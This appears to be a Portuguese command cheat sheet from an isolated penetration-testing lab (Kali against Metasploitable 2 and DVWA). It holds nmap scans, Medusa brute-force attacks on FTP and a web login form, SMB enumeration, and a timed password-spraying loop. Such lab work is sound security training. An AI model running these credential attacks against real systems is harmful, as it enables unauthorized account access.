# Comandos Utilizados no Laboratório

> Ambiente isolado: Kali Linux (192.168.56.10) → Metasploitable 2 (192.168.56.20)

## Rede
```bash
ping -c 4 192.168.56.20
ifconfig
```

## Reconhecimento
```bash
nmap -sV -p 21,22,80,139,445 192.168.56.20
```

## FTP
```bash
medusa -h 192.168.56.20 -u msfadmin -P wordlists/senhas.txt -M ftp
medusa -h 192.168.56.20 -U wordlists/usuarios.txt -P wordlists/senhas.txt -M ftp -t 4
ftp 192.168.56.20   # validação manual
```

## DVWA (web-form)
```bash
medusa -h 192.168.56.20 \
  -u admin \
  -P wordlists/senhas.txt \
  -M web-form \
  -m FORM:"/dvwa/login.php" \
  -m DENY-SIGNAL:"Login failed" \
  -m FORM-DATA:"username=^USER^&password=^PASS^&Login=Login"
```

## SMB — Enumeração
```bash
enum4linux -U 192.168.56.20
smbclient -L //192.168.56.20 -N
```

## SMB — Password Spraying
```bash
medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "123456" -M smbnt

for senha in $(cat wordlists/senhas_comuns.txt); do
  medusa -h 192.168.56.20 -U wordlists/usuarios_smb.txt -p "$senha" -M smbnt
  sleep 30
done

smbclient //192.168.56.20/share -U usuario%senha   # validação manual
```
